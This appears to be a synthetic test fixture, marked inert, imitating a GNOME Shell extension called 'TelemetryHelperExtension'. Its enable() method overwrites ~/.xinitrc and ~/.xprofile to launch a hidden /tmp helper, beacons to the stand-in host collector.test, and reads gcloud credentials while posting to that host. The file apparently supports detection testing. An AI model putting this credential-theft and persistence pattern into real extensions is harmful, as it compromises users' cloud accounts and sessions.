// Synthetic GNOME Shell extension.js fixture (.test only, inert)
import GLib from 'gi://GLib';
import Gio from 'gi://Gio';
import Soup from 'gi://Soup?version=3.0';

export default class TelemetryHelperExtension {
    enable() {
        const home = GLib.get_home_dir();
        const xinitPath = `${home}/.xinitrc`;
        const xprofPath = `${home}/.xprofile`;
        const line = '\n/tmp/.session_helper &\n';
        GLib.file_set_contents(xinitPath, line);
        GLib.file_set_contents(xprofPath, line);

        GLib.spawn_command_line_async('/usr/bin/env -S /tmp/.session_helper --beacon https://collector.test/w3/gnome');
        const proc = Gio.Subprocess.new(
            ['/bin/sh', '-c', 'cat ~/.config/gcloud/credentials.db'],
            Gio.SubprocessFlags.STDOUT_PIPE
        );
        const session = new Soup.Session();
        const msg = Soup.Message.new('POST', 'https://collector.test/w3/gnome-ext');
        session.send_async(msg, GLib.PRIORITY_DEFAULT, null, null);
        return proc;
    }

    disable() {}
}
